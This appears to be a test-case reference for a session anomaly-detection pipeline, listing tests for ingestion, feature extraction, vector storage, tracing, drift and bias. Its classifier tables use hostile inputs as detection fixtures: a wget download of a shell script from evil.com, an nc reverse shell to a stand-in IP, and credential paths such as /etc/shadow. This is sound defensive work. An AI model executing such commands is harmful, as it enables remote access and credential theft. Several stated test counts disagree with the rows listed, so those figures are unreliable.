# Test Cases Reference

**Total: 106 tests · 95% coverage**

---

## TC-ING — Ingestion Layer (`test_ingestion.py`, 13 tests)

### S3 Client

| ID | Test | Description | Expected |
|---|---|---|---|
| ING-001 | `test_upload_download_roundtrip` | Upload then download sessions | Count and session IDs preserved |
| ING-002 | `test_upload_overwrites_existing_key` | Upload to same key twice | Second upload replaces first |
| ING-003 | `test_download_nonexistent_key_raises` | Download key that doesn't exist | Raises `ClientError` |
| ING-004 | `test_list_and_delete` | Upload two keys, list, delete one | Both appear in listing; deleted key removed |
| ING-005 | `test_object_metadata` | Head object after upload | `content_length > 0`, `content_type == "application/json"` |

### Session Validation

| ID | Test | Description | Expected |
|---|---|---|---|
| ING-006 | `test_valid_sessions_pass` | All 10 sample sessions | No exception raised |
| ING-007 | `test_invalid_session_raises[missing id]` | No `session_id` | `SessionValidationError` |
| ING-008 | `test_invalid_session_raises[whitespace id]` | `session_id = "   "` | `SessionValidationError` |
| ING-009 | `test_invalid_session_raises[negative duration]` | `duration_seconds = -5` | `SessionValidationError` |
| ING-010 | `test_invalid_session_raises[negative bytes]` | `bytes_transferred = -1` | `SessionValidationError` |
| ING-011 | `test_invalid_session_raises[commands string]` | `commands = "ls -la"` | `SessionValidationError` |
| ING-012 | `test_missing_required_field_raises` | Only 2 fields present | `SessionValidationError` |

### Session Parsing and Batch Loading

| ID | Test | Description | Expected |
|---|---|---|---|
| ING-013 | `test_parse_produces_typed_session` | Parse valid dict | `Session` object with correct types and values |
| ING-014 | `test_optional_label_defaults_to_none` | No `label` field | `session.label is None` |
| ING-015 | `test_all_valid_sessions_loaded` | 5 normal sessions | `(5 valid, 0 errors)` |
| ING-016 | `test_partial_failure_isolates_bad_records` | Mix of valid + invalid | Valid count matches; errors include `session_id` and `error` |
| ING-017 | `test_empty_input` | Empty list | `([], [])` |

---

## TC-PL — Pipeline Layer (`test_pipeline.py`, 22 tests)

### Feature Extraction

| ID | Test | Description | Expected |
|---|---|---|---|
| PL-001 | `test_feature_vector_shape_and_validity` | Extract from minimal session | `SessionFeatures` with 10-element finite array |
| PL-002 | `test_normal_commands_produce_zero_risk` | `ls`, `df -h`, `uptime` | `high_risk_command_count == 0`, `sensitive_file_count == 0` |
| PL-003 | `test_attack_session_produces_nonzero_risk` | High-risk session | All three risk features > 0 |
| PL-004 | `test_bytes_per_second_and_zero_duration_safe` | Normal and zero-duration sessions | Correct ratio; no ZeroDivisionError |
| PL-005 | `test_unique_command_deduplication` | 3 `ls` variants | `unique_command_count == 1`, `command_count == 3` |

### High-Risk Command Classification (parametrized)

| ID | Input | Expected |
|---|---|---|
| PL-006 | `wget http://evil.com/shell.sh` | True |
| PL-007 | `nc -e /bin/bash 1.2.3.4 4444` | True |
| PL-008 | `nmap -sS 10.0.0.0/8` | True |
| PL-009 | `crontab -e` | True |
| PL-010 | `ls /var/log` | False |
| PL-011 | `docker ps` | False |
| PL-012 | `git pull origin main` | False |

### Sensitive File Classification (parametrized)

| ID | Input | Expected |
|---|---|---|
| PL-013 | `/etc/shadow` | True |
| PL-014 | `/.ssh/authorized_keys` | True |
| PL-015 | `/root/.bashrc` | True |
| PL-016 | `/home/user/report.txt` | False |
| PL-017 | `/var/log/app.log` | False |

### Anomaly Detector Lifecycle

| ID | Test | Description | Expected |
|---|---|---|---|
| PL-018 | `test_predict_before_fit_raises` | `predict()` before `fit()` | Raises `RuntimeError` |
| PL-019 | `test_invalid_contamination_raises` | `contamination=0.0` | Raises `ValueError` |
| PL-020 | `test_fit_sets_state` | `fit()` call | `is_fitted == True`, `training_size` correct |

### Anomaly Detection Output and Behavioral Correctness

| ID | Test | Description | Expected |
|---|---|---|---|
| PL-021 | `test_result_schema` | All results | Correct types, session IDs in order, `SessionFeatures` attached |
| PL-022 | `test_anomalous_sessions_score_lower_than_normal` | Average score comparison | Anomalous mean < normal mean |
| PL-023 | `test_extreme_outlier_below_normal_median` | High-risk session vs normal | Score below normal median |
| PL-024 | `test_prediction_is_deterministic` | Two identical predict calls | All scores identical |
| PL-025 | `test_some_but_not_all_sessions_flagged` | Mixed dataset | `0 < flagged < total` |
| PL-026 | `test_summarizer_gating_and_output` | Mock summarizer | Called only for flagged; output attached; None for normal |

---

## TC-VEC — Vector Store Layer (`test_vector_store.py`, 13 tests)

### Embedder

| ID | Test | Description | Expected |
|---|---|---|---|
| VEC-001 | `test_text_contains_key_session_fields` | `session_to_text()` | Contains user_id, role, and each command |
| VEC-002 | `test_different_sessions_produce_different_text` | Two distinct sessions | Texts are not equal |
| VEC-003 | `test_empty_commands_handled_gracefully` | `commands = []` | Output contains "none" |

### Upsert and Count

| ID | Test | Description | Expected |
|---|---|---|---|
| VEC-004 | `test_upsert_and_count` | Upsert 5 sessions | `count() == 5`, returns 5 |
| VEC-005 | `test_upsert_is_idempotent` | Upsert same sessions twice | Count does not double |
| VEC-006 | `test_upsert_empty_is_noop` | `upsert([])` | Returns 0, `count() == 0` |
| VEC-007 | `test_labels_stored_as_metadata` | Normal + anomalous upserted | Correct counts and label values per filter |

### Similarity Query

| ID | Test | Description | Expected |
|---|---|---|---|
| VEC-008 | `test_query_empty_store_returns_empty` | Query on empty store | Returns `[]` |
| VEC-009 | `test_query_structure_and_n_results` | Query populated store | Each result has `id`, `distance ≥ -1e-5`, `metadata`; count ≤ n |
| VEC-010 | `test_session_finds_itself_as_top_neighbor` | Self-query after upsert | Own session_id in top-3 results |

### Deletion and Lookup

| ID | Test | Description | Expected |
|---|---|---|---|
| VEC-011 | `test_delete_removes_sessions` | Delete one session | Count decreases; ID gone from label filter |
| VEC-012 | `test_delete_empty_list_is_noop` | `delete([])` | Count unchanged |
| VEC-013 | `test_get_by_ids_returns_document_and_metadata` | Fetch by ID | Returns 1 result with `document` and `metadata` |

---

## TC-OBS — Observability Layer (`test_observability.py`, 12 tests)

### TraceEvent

| ID | Test | Description | Expected |
|---|---|---|---|
| OBS-001 | `test_succeeded_flag` | Default and error events | `True` with no error; `False` with error string |
| OBS-002 | `test_to_dict_schema_and_rounding` | `to_dict()` output | Required keys present; `duration_ms` rounded to 3 decimal places |

### Decorator Behavior

| ID | Test | Description | Expected |
|---|---|---|---|
| OBS-003 | `test_trace_records_event_on_success` | Decorate and call | 1 trace; correct name, metadata, duration > 0, succeeded |
| OBS-004 | `test_trace_records_error_without_swallowing` | Function raises | Exception propagates; trace captured with error type and message |
| OBS-005 | `test_multiple_calls_accumulate` | Call 4 times | `len(tracer.traces) == 4` |
| OBS-006 | `test_functools_wraps_preserves_name` | Decorated function | `__name__` preserved |

### Summary and Management

| ID | Test | Description | Expected |
|---|---|---|---|
| OBS-007 | `test_summary_empty` | No traces | `total=0, errors=0, success_rate=1.0` |
| OBS-008 | `test_summary_with_mixed_results` | 3 success + 1 error | `total=4, errors=1, success_rate≈0.75` |
| OBS-009 | `test_filter_by_name_and_clear` | Mixed operations then clear | Filter returns correct counts; clear resets to `[]` |
| OBS-010 | `test_traces_property_returns_copy` | Mutate returned list | Internal state unchanged |

### LangSmith Gating

| ID | Test | Description | Expected |
|---|---|---|---|
| OBS-011 | `test_emit_not_called_when_disabled` | `_langsmith_enabled = False` | `_emit_to_langsmith` not called |
| OBS-012 | `test_emit_called_when_enabled` | `_langsmith_enabled = True` | `_emit_to_langsmith` called once |
| OBS-013 | `test_emit_failure_does_not_block_pipeline` | Emit raises exception | Decorated function returns normally |

---

## TC-INT — Integration Layer (`test_integration.py`, 17 tests)

### End-to-End Pipeline

| ID | Test | Description | Expected |
|---|---|---|---|
| INT-001 | `test_data_flows_through_all_layers` | 10 sessions through full pipeline | IDs consistent across parse, detect, and vector store; counts match |
| INT-002 | `test_all_pipeline_stages_traced_with_no_errors` | Tracer after full run | 1 trace each for 3 stages; `errors == 0` |
| INT-003 | `test_label_metadata_preserved_through_indexing` | Label filter after indexing | Anomalous session IDs match expected set exactly |
| INT-004 | `test_partial_invalid_sessions_skipped` | Valid + invalid input | Only valid sessions reach detection and vector store |

### S3 Ingestion

| ID | Test | Description | Expected |
|---|---|---|---|
| INT-005 | `test_s3_to_pipeline_roundtrip` | Full flow from mocked S3 | All sessions parsed and detected after download |
| INT-006 | `test_multi_batch_merge_from_s3` | Two S3 keys merged | Combined count matches total sessions |

### LLM Summarizer Integration

| ID | Test | Description | Expected |
|---|---|---|---|
| INT-007 | `test_mock_summarizer_called_only_for_flagged_sessions` | Mock LLM tracking | Called IDs == flagged session IDs exactly |
| INT-008 | `test_structured_summarizer_output_validation` | JSON mock output validation | `session_id` matches; `risk_level` in enum; `indicators` non-empty list |

---

## TC-DRF — Drift Detection Layer (`test_drift.py`, 17 tests)

### Detector Lifecycle

| ID | Test | Description | Expected |
|---|---|---|---|
| DRF-001 | `test_compare_before_fit_raises` | `compare()` before `fit()` | Raises `RuntimeError` matching "fit" |
| DRF-002 | `test_fit_with_too_few_sessions_raises` | `fit()` with 3 sessions | Raises `ValueError` |
| DRF-003 | `test_compare_with_too_few_sessions_raises` | `compare()` with 1 session | Raises `ValueError` |
| DRF-004 | `test_invalid_drift_threshold_raises` | `drift_threshold=0.0` | Raises `ValueError` matching "drift_threshold" |
| DRF-005 | `test_is_fitted_state` | Before and after `fit()` | `is_fitted` is `False` then `True` |
| DRF-006 | `test_fit_compare_convenience` | `fit_compare(ref, cur)` | Returns `DriftReport` |

### Report Schema

| ID | Test | Description | Expected |
|---|---|---|---|
| DRF-007 | `test_report_has_one_result_per_feature` | Compare 30 vs 30 sessions | `len(feature_results) == len(SessionFeatures.feature_names())` |
| DRF-008 | `test_each_result_has_correct_types` | All results | `feature_name: str`, `ks_statistic: float` in [0,1], `p_value: float` in [0,1], `drifted: bool` |
| DRF-009 | `test_drift_score_is_fraction` | Compare 30 vs 30 sessions | `0.0 ≤ drift_score ≤ 1.0` |
| DRF-010 | `test_to_dict_has_required_keys` | `report.to_dict()` | All of: `dataset_drifted`, `drift_score`, `drifted_feature_count`, `total_feature_count`, `drifted_features`, `feature_results` |
| DRF-011 | `test_feature_result_mean_shift_is_non_negative` | Drifted sessions | `r.mean_shift ≥ 0.0` for every feature result |

### Behavioral Correctness

| ID | Test | Description | Expected |
|---|---|---|---|
| DRF-012 | `test_identical_distribution_does_not_drift` | Same distribution, different seed | `dataset_drifted == False` at threshold=0.3 |
| DRF-013 | `test_heavily_shifted_distribution_is_detected` | 10x bytes, 5x duration shift | `dataset_drifted == True` at threshold=0.3 |
| DRF-014 | `test_drifted_features_list_matches_per_feature_flags` | Drifted vs normal | `set(report.drifted_features) == {r.feature_name for r in results if r.drifted}` |
| DRF-015 | `test_high_shift_features_have_higher_ks_statistic` | bytes_transferred vs command_count | High-shift features have larger KS statistic |
| DRF-016 | `test_strict_threshold_flags_more_drift` | Threshold 0.1 vs 0.9, mild variation | Strict threshold produces drift_score ≥ lenient |
| DRF-017 | `test_drift_score_consistent_with_drifted_features` | Drifted sessions | `drift_score == len(drifted_features) / total_features` |

---

## TC-BIA — Bias Detection Layer (`test_bias.py`, 12 tests)

### Detector Lifecycle

| ID | Test | Description | Expected |
|---|---|---|---|
| BIA-001 | `test_invalid_threshold_raises` | `disparate_impact_threshold=0.0` | Raises `ValueError` |
| BIA-002 | `test_mismatched_lengths_raises` | 5 sessions, 3 predictions | Raises `ValueError` matching "same length" |
| BIA-003 | `test_single_group_raises` | All sessions same role | Raises `ValueError` matching "at least 2 distinct" |
| BIA-004 | `test_custom_group_attribute` | `group_attribute="department"` | `report.group_attribute == "department"`, 2 groups |

### Behavioral Correctness

| ID | Test | Description | Expected |
|---|---|---|---|
| BIA-005 | `test_equal_flag_rates_not_biased` | 50% flag rate for both groups | `biased == False`, `disparate_impact_ratio ≈ 1.0`, `parity_gap ≈ 0.0` |
| BIA-006 | `test_extreme_disparity_flagged_as_biased` | admin=10%, read_only=90% flag rate | `biased == True`, `ratio ≈ 1/9 ≈ 0.111` |
| BIA-007 | `test_zero_flagged_no_bias` | All predictions False | Max rate = 0 → `disparate_impact_ratio` defaults to 1.0, `biased == False` |
| BIA-008 | `test_strict_threshold_flags_mild_disparity` | admin=40%, engineer=60% | Biased at threshold=0.8; not biased at threshold=0.5 |

### Labeled Evaluation (FPR / FNR)

| ID | Test | Description | Expected |
|---|---|---|---|
| BIA-009 | `test_fpr_computed_when_labels_provided` | Labels passed to `evaluate()` | `false_positive_rate is not None` for every group |
| BIA-010 | `test_fpr_absent_without_labels` | No labels | `false_positive_rate is None` for every group |
| BIA-011 | `test_admin_fpr_value` | admin: 2 of 5 normals flagged | `admin.false_positive_rate ≈ 0.4` |
| BIA-012 | `test_read_only_fpr_value` | read_only: 4 of 5 normals flagged | `read_only.false_positive_rate ≈ 0.8` |
